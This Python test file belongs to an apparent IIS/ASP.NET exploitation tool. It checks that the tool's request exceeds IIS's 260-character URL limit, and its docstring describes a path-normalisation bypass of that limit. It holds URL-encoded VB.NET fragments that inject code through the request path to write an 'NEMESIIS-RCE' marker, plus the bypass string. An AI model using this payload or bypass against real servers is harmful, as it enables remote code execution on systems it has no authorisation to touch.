r"""OUR delivery shape exceeds the stock 260-char URL limit -- nothing more than that.

Measured 2026-12-10 against a live IIS/8.5 host: 250-char path -> 404, 260 -> 400.
Our shortest request is ~597 chars and the most aggressive minimisation we could build
is ~418, so our shape cannot be delivered there.

CORRECTION 2026-12-13: v0.0.19 concluded from this that the *technique* was structurally
impossible against such hosts. That was wrong. Searchlight's writeup (public) documents
that the 260 check runs against the normalised Request.Path, and that a path-info tail of
the form ``/?\..\..\..`` collapses Request.Path to ``/`` -- letting an arbitrarily long
request pass, "regardless of length limitations".

So the honest claim is narrower: *our implementation* does not fit. The bypass exists and
is unimplemented. This test pins only the measured length fact, so it will fail if we ever
shorten delivery -- and it must not be read as evidence that those hosts are untestable.
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from nemesiis import engine

CARRIER = ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15788.0_none_a5dd23fe06c504ac")
MINIMAL = [  # most aggressive form that still compiles and writes a marker
    ":%E2%80%9D,1)", "End%20Sub", "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
    "r.Write(%E2%80%9CNEMESIIS-RCE:%E2%80%9D)",
    "End%20Sub", "Sub%20R(__ctrl)", "'nv",
]


def _len(body, dots=4):
    return len(engine.path_universal(CARRIER, body, "UniqXy", dots=dots))


def test_our_shape_exceeds_the_stock_url_limit():
    """The measured fact. NOT a claim that the host is untestable -- see the docstring."""
    n = _len(MINIMAL)
    assert n > 260, (
        "our minimal request now fits 260 chars (%d) -- if delivery really was "
        "shortened, update the CHANGELOG and this docstring rather than leaving a "
        "stale claim about the limit" % n)


def test_current_payload_is_larger_than_the_minimum():
    assert _len(engine.build_body("deadbeef")) > _len(MINIMAL)
